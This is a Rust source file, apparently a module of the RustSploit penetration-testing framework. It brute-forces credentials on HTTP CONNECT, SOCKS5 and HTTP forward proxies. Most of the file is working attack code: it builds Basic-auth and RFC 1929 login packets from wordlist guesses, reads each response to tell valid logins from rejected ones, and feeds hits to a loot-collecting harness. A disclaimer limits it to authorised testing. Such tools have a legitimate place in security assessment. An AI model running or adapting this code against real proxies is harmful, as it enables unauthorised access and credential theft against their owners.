//! Proxy Authentication Bruteforce Module
//!
//! Bruteforces authenticated proxies: HTTP CONNECT (Basic auth), SOCKS5
//! (username/password), and HTTP forward proxies. Harness concerns
//! (wordlists, streaming, retries, loot) live in `creds_helper` + the engine.
//!
//! The CONNECT/forward probe destinations default to httpbin.org; override
//! with `setg proxy_connect_target <host:port>` /
//! `setg proxy_forward_url <http://host/path>` to use an owned target the
//! proxy is known to reach.
//!
//! FOR AUTHORIZED PENETRATION TESTING ONLY.

use anyhow::Result;
use base64::Engine as _;
use colored::Colorize;
use std::time::Duration;
use tokio::io::{AsyncReadExt, AsyncWriteExt};

use crate::module::{ModuleCtx, ModuleOutcome};
use crate::utils::LoginResult;
use crate::utils::cfg_prompt_default;
use crate::utils::creds_helper::{self, CredsRun};

pub(crate) fn info() -> crate::module_info::ModuleInfo {
    crate::module_info::ModuleInfo {
        name: "Proxy Bruteforce".to_string(),
        description: "Bruteforces proxy authentication for HTTP CONNECT (Basic auth), SOCKS5 (username/password), and HTTP forward proxies. Supports combo, spray, and credential file modes.".to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![],
        disclosure_date: None,
        rank: crate::module_info::ModuleRank::Normal,
        default_port: None,
    }
}

// ============================================================================
// PROXY AUTH TYPES
// ============================================================================

#[derive(Clone, Copy, Debug)]
enum ProxyType {
    HttpConnect,
    Socks5,
    HttpForward,
}

impl ProxyType {
    fn from_str(s: &str) -> Self {
        match s.trim().to_lowercase().as_str() {
            "socks5" | "socks" => Self::Socks5,
            "http_forward" | "forward" | "transparent" => Self::HttpForward,
            _ => Self::HttpConnect,
        }
    }

    fn name(&self) -> &'static str {
        match self {
            Self::HttpConnect => "HTTP CONNECT",
            Self::Socks5 => "SOCKS5",
            Self::HttpForward => "HTTP Forward",
        }
    }

    fn default_port(&self) -> u16 {
        match self {
            Self::HttpConnect => 8080,
            Self::Socks5 => 1080,
            Self::HttpForward => 3128,
        }
    }
}

/// Probe destinations, overridable via global options (see module docs).
struct ProbeTargets {
    connect_target: String,
    forward_url: String,
    forward_host: String,
}

fn probe_targets() -> ProbeTargets {
    let stores = crate::tenant::resolve();
    let globals = stores.global_options();
    let connect_target = globals
        .try_get("proxy_connect_target")
        .filter(|s| !s.trim().is_empty())
        .unwrap_or_else(|| "httpbin.org:80".to_string());
    let forward_url = globals
        .try_get("proxy_forward_url")
        .filter(|s| !s.trim().is_empty())
        .unwrap_or_else(|| "http://httpbin.org/ip".to_string());
    let forward_host = match url::Url::parse(&forward_url) {
        Ok(parsed) => match (parsed.host_str(), parsed.port()) {
            (Some(h), Some(p)) => crate::utils::network::format_host_port(h, p),
            (Some(h), None) => h.to_string(),
            _ => "httpbin.org".to_string(),
        },
        Err(e) => {
            tracing::trace!(
                "proxy_forward_url '{}' not a full URL ({e}); parsing authority",
                forward_url
            );
            let after_scheme = match forward_url.split_once("://") {
                Some((_, rest)) => rest,
                None => forward_url.as_str(),
            };
            match after_scheme.split('/').next() {
                Some(h) if !h.is_empty() => h.to_string(),
                _ => "httpbin.org".to_string(),
            }
        }
    };
    ProbeTargets {
        connect_target,
        forward_url,
        forward_host,
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let proxy_type_input = cfg_prompt_default(
        "proxy_type",
        "Proxy type (http_connect/socks5/http_forward)",
        "http_connect",
    )
    .await?;
    if ctx.is_cancelled() {
        return Ok(ModuleOutcome::ok());
    }
    let proxy_type = ProxyType::from_str(&proxy_type_input);
    let targets = probe_targets();
    if !ctx.prompt_only && !crate::utils::is_batch_mode() {
        crate::mprintln!("[*] Proxy type: {}", proxy_type.name().cyan());
    }

    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "proxy",
            default_port: proxy_type.default_port(),
            source_module: "creds/generic/proxy_bruteforce",
            // No built-in defaults: wordlists are required.
            defaults: &[],
            password_only: false,
            skip_precheck: false,
        },
        move |host, port, user, pass, timeout| {
            let targets = ProbeTargets {
                connect_target: targets.connect_target.clone(),
                forward_url: targets.forward_url.clone(),
                forward_host: targets.forward_host.clone(),
            };
            async move { try_proxy_auth(proxy_type, &targets, &host, port, &user, &pass, timeout).await }
        },
    )
    .await
}

/// Dispatch to the right auth function based on proxy type.
async fn try_proxy_auth(
    proxy_type: ProxyType,
    targets: &ProbeTargets,
    target: &str,
    port: u16,
    user: &str,
    pass: &str,
    timeout: Duration,
) -> LoginResult {
    match proxy_type {
        ProxyType::HttpConnect => {
            try_http_connect_auth(targets, target, port, user, pass, timeout).await
        }
        ProxyType::Socks5 => try_socks5_auth(target, port, user, pass, timeout).await,
        ProxyType::HttpForward => {
            try_http_forward_auth(targets, target, port, user, pass, timeout).await
        }
    }
}

fn err(message: impl Into<String>, retryable: bool) -> LoginResult {
    LoginResult::Error {
        message: message.into(),
        retryable,
    }
}

/// Lossy text of the first `n` bytes, or a protocol error when `n` is out
/// of range (cannot happen for a `read` into `buf`, checked form anyway).
fn lossy_prefix(buf: &[u8], n: usize) -> std::result::Result<String, LoginResult> {
    match buf.get(..n) {
        Some(b) => Ok(String::from_utf8_lossy(b).to_string()),
        None => Err(err("proxy response slice out of range", false)),
    }
}

fn first_line(resp: &str) -> String {
    match resp.lines().next() {
        Some(l) => l.to_string(),
        None => "<empty response>".to_string(),
    }
}

/// Try HTTP CONNECT proxy with Basic auth.
async fn try_http_connect_auth(
    targets: &ProbeTargets,
    target: &str,
    port: u16,
    user: &str,
    pass: &str,
    dur: Duration,
) -> LoginResult {
    let addr = crate::utils::network::format_host_port(target, port);

    let stream = match crate::utils::network::tcp_connect(&addr, dur).await {
        Ok(s) => s,
        Err(e) => return err(e.to_string(), true),
    };
    let mut stream = stream;

    // Basic auth header (base64 alphabet makes header injection impossible).
    let cred = base64::engine::general_purpose::STANDARD.encode(format!("{user}:{pass}"));
    let connect_host = match targets.connect_target.rsplit_once(':') {
        Some((h, p))
            if !p.is_empty()
                && p.chars().all(|c| c.is_ascii_digit())
                && (!h.contains(':') || h.starts_with('[')) =>
        {
            h
        }
        _ => &targets.connect_target,
    };
    // The header block must be terminated by a blank line. Without it the proxy
    // never sees end-of-headers, waits for more, and the attempt always ends
    // in a read timeout — no credential could ever be confirmed.
    let req = format!(
        "CONNECT {} HTTP/1.1\r\nHost: {}\r\nProxy-Authorization: Basic {}\r\n\r\n",
        targets.connect_target, connect_host, cred
    );

    if let Err(e) = tokio::time::timeout(dur, stream.write_all(req.as_bytes())).await {
        return err(format!("Write timeout: {}", e), true);
    }

    let mut buf = [0u8; 1024];
    let n = match tokio::time::timeout(dur, stream.read(&mut buf)).await {
        Ok(Ok(n)) if n > 0 => n,
        Ok(Ok(n)) => {
            tracing::trace!("proxy read returned {n} bytes (empty)");
            return err("Empty response", false);
        }
        Ok(Err(e)) => return err(e.to_string(), true),
        Err(e) => return err(format!("Read timeout: {e}"), true),
    };

    let resp = match lossy_prefix(&buf, n) {
        Ok(s) => s,
        Err(e) => return e,
    };
    // Parse the HTTP status line. Matching the bare string "200" anywhere in the
    // response (e.g. `Content-Length: 200`, a Date, or a Via header) produced
    // false-positive "valid proxy" results — only the status code counts.
    match http_status_code(&resp) {
        Some(c) if (200..=299).contains(&c) => LoginResult::Success,
        Some(407) | Some(401) | Some(403) => LoginResult::AuthFailed,
        // Gateway/upstream failures are transient, not a credential verdict.
        Some(408 | 502 | 503 | 504) => err("HTTP 502/503/504/408 — upstream/proxy transient", true),
        Some(c) => err(format!("HTTP {c}"), false),
        None => err(format!("non-HTTP response: {}", first_line(&resp)), false),
    }
}

/// Extract the numeric status code from an HTTP response's status line
/// (`HTTP/1.1 200 ...`). Returns None when the first line isn't an HTTP status
/// line, so a "200" appearing elsewhere in the response can't be mistaken for a
/// 200 OK.
fn http_status_code(resp: &str) -> Option<u16> {
    let first = resp.lines().next()?;
    if !first.starts_with("HTTP/") {
        return None;
    }
    first
        .split_whitespace()
        .nth(1)
        .and_then(|tok| match tok.parse::<u16>() {
            Ok(c) => Some(c),
            Err(e) => {
                tracing::trace!("non-numeric HTTP status token '{}': {e}", tok);
                None
            }
        })
}

/// Try SOCKS5 proxy with username/password auth (RFC 1929).
async fn try_socks5_auth(
    target: &str,
    port: u16,
    user: &str,
    pass: &str,
    dur: Duration,
) -> LoginResult {
    let addr = crate::utils::network::format_host_port(target, port);

    let mut stream = match crate::utils::network::tcp_connect(&addr, dur).await {
        Ok(s) => s,
        Err(e) => return err(e.to_string(), true),
    };

    // SOCKS5 greeting: version 5, 1 method, username/password (0x02)
    match tokio::time::timeout(dur, stream.write_all(&[0x05, 0x01, 0x02])).await {
        Ok(Ok(())) => {}
        Ok(Err(e)) => {
            tracing::trace!("SOCKS5 greeting write failed: {e}");
            return err("Greeting write failed", true);
        }
        Err(e) => {
            tracing::trace!("SOCKS5 greeting write timed out: {e}");
            return err("Greeting timeout", true);
        }
    }

    let mut buf = [0u8; 2];
    match tokio::time::timeout(dur, stream.read_exact(&mut buf)).await {
        Ok(Ok(n)) => {
            tracing::trace!("SOCKS5 greeting read_exact returned {n} bytes");
        }
        Ok(Err(e)) => {
            tracing::trace!("SOCKS5 greeting read failed: {e}");
            return err(format!("Greeting read failed: {e}"), true);
        }
        Err(e) => {
            tracing::trace!("SOCKS5 greeting read timed out: {e}");
            return err("Greeting response timeout", true);
        }
    }

    let [version, method] = buf;
    if version != 0x05 {
        return err("Not SOCKS5", false);
    }
    if method != 0x02 {
        return err(format!("Auth method {method} not user/pass"), false);
    }

    // RFC 1929 username/password auth
    let user_bytes = user.as_bytes();
    let pass_bytes = pass.as_bytes();
    let (Ok(user_len), Ok(pass_len)) = (
        u8::try_from(user_bytes.len()),
        u8::try_from(pass_bytes.len()),
    ) else {
        return err("Credentials too long (max 255 bytes each)", false);
    };

    let mut auth_pkt = vec![0x01u8]; // version
    auth_pkt.push(user_len);
    auth_pkt.extend_from_slice(user_bytes);
    auth_pkt.push(pass_len);
    auth_pkt.extend_from_slice(pass_bytes);

    match tokio::time::timeout(dur, stream.write_all(&auth_pkt)).await {
        Ok(Ok(())) => {}
        Ok(Err(e)) => {
            tracing::trace!("SOCKS5 auth write failed: {e}");
            return err("Auth write failed", true);
        }
        Err(e) => {
            tracing::trace!("SOCKS5 auth write timed out: {e}");
            return err("Auth write timeout", true);
        }
    }

    let mut resp = [0u8; 2];
    match tokio::time::timeout(dur, stream.read_exact(&mut resp)).await {
        Ok(Ok(n)) => {
            tracing::trace!("SOCKS5 auth read_exact returned {n} bytes");
        }
        Ok(Err(e)) => {
            tracing::trace!("SOCKS5 auth read failed: {e}");
            return err(format!("Auth read failed: {e}"), true);
        }
        Err(e) => {
            tracing::trace!("SOCKS5 auth read timed out: {e}");
            return err("Auth response timeout", true);
        }
    }

    // RFC 1929: reply is [version=0x01, status]; status 0x00 == success. Require
    // the auth-subnegotiation version byte so a server echoing garbage like
    // [0x05,0x00] can't be read as a successful auth.
    let [resp_version, resp_status] = resp;
    if resp_version == 0x01 && resp_status == 0x00 {
        LoginResult::Success
    } else {
        LoginResult::AuthFailed
    }
}

/// Try HTTP forward proxy with Basic auth.
async fn try_http_forward_auth(
    targets: &ProbeTargets,
    target: &str,
    port: u16,
    user: &str,
    pass: &str,
    dur: Duration,
) -> LoginResult {
    let addr = crate::utils::network::format_host_port(target, port);

    let mut stream = match crate::utils::network::tcp_connect(&addr, dur).await {
        Ok(s) => s,
        Err(e) => return err(e.to_string(), true),
    };

    let cred = base64::engine::general_purpose::STANDARD.encode(format!("{user}:{pass}"));
    let req = format!(
        "GET {} HTTP/1.1\r\nHost: {}\r\nProxy-Authorization: Basic {}\r\nConnection: close\r\n\r\n",
        targets.forward_url, targets.forward_host, cred
    );

    match tokio::time::timeout(dur, stream.write_all(req.as_bytes())).await {
        Ok(Ok(())) => {}
        Ok(Err(e)) => {
            tracing::trace!("HTTP proxy request write failed: {e}");
            return err("Write failed", true);
        }
        Err(e) => {
            tracing::trace!("HTTP proxy request write timed out: {e}");
            return err("Write timeout", true);
        }
    }

    const MAX_FWD_RESP: usize = 4096;
    let expect_httpbin_origin = targets.forward_url.contains("httpbin.org");
    let deadline = tokio::time::Instant::now() + dur;
    let mut collected: Vec<u8> = Vec::with_capacity(1024);
    let mut chunk = [0u8; 1024];

    loop {
        let Some(remaining) = deadline.checked_duration_since(tokio::time::Instant::now()) else {
            if collected.is_empty() {
                return err("Read timeout", true);
            }
            break;
        };
        if remaining.is_zero() {
            if collected.is_empty() {
                return err("Read timeout", true);
            }
            break;
        }
        match tokio::time::timeout(remaining, stream.read(&mut chunk)).await {
            Ok(Ok(0)) => {
                if collected.is_empty() {
                    tracing::trace!("HTTP forward proxy returned empty response");
                    return err("Empty response", false);
                }
                break;
            }
            Ok(Ok(n)) => {
                let take = n.min(MAX_FWD_RESP.saturating_sub(collected.len()));
                if let Some(slice) = chunk.get(..take) {
                    collected.extend_from_slice(slice);
                }
                let text = String::from_utf8_lossy(&collected);
                if let Some(code) = http_status_code(&text) {
                    if !(200..=299).contains(&code) {
                        break;
                    }
                    if !expect_httpbin_origin || text.contains("origin") {
                        break;
                    }
                }
                if collected.len() >= MAX_FWD_RESP {
                    break;
                }
            }
            Ok(Err(e)) => {
                if collected.is_empty() {
                    return err(format!("Read error: {e}"), true);
                }
                break;
            }
            Err(e) => {
                if collected.is_empty() {
                    return err(format!("Read timeout: {e}"), true);
                }
                break;
            }
        }
    }

    let resp = String::from_utf8_lossy(&collected);
    // Status code from the status line, not a substring scan (a `200` in a header
    // value would false-positive). httpbin echoes the client IP in an "origin"
    // field, so a genuine forward succeeds with 2xx + that marker.
    match http_status_code(&resp) {
        Some(c) if (200..=299).contains(&c) => {
            if !expect_httpbin_origin || resp.contains("origin") {
                LoginResult::Success
            } else {
                err(
                    format!("HTTP {} (missing expected body marker)", first_line(&resp)),
                    false,
                )
            }
        }
        Some(407) | Some(401) | Some(403) => LoginResult::AuthFailed,
        Some(408 | 502 | 503 | 504) => err("HTTP 502/503/504/408 — upstream/proxy transient", true),
        _ => err(format!("HTTP {}", first_line(&resp)), false),
    }
}

/// Pre-flight validation: wordlist/credential-file paths and port values
/// that are already resolved (globals / API custom_prompts) are checked once,
/// so a bad option fails the run here instead of once per host.
async fn proxy_bruteforce_pre_check(ctx: &crate::module::ModuleCtx) -> anyhow::Result<()> {
    crate::utils::precheck::validate_common(ctx).await
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/proxy_bruteforce",
    native,
    pre_check = proxy_bruteforce_pre_check
);

#[cfg(test)]
mod tests {
    use super::{ProxyType, http_status_code};

    #[test]
    fn status_code_from_status_line_only() {
        // audit-allow: test
        let resp407 = "HTTP/1.1 407 Proxy Authentication Required\r\n";
        assert_eq!(http_status_code(resp407), Some(407)); // audit-allow: test
        assert_eq!(http_status_code("HTTP/1.0 200 OK\r\n"), Some(200)); // audit-allow: test
        // A bare "200" in a header/body must not read as a status.
        assert_eq!(http_status_code("length: 200 bytes"), None); // audit-allow: test
        assert_eq!(http_status_code(""), None); // audit-allow: test
        assert_eq!(http_status_code("HTTP/1.1 two-hundred\r\n"), None); // audit-allow: test
    }

    #[test]
    fn proxy_type_names_round_trip() {
        // audit-allow: test
        assert_eq!(ProxyType::from_str("socks5").default_port(), 1080); // audit-allow: test
        assert_eq!(ProxyType::from_str("forward").default_port(), 3128); // audit-allow: test
        assert_eq!(ProxyType::from_str("nonsense").default_port(), 8080); // audit-allow: test
    }
}
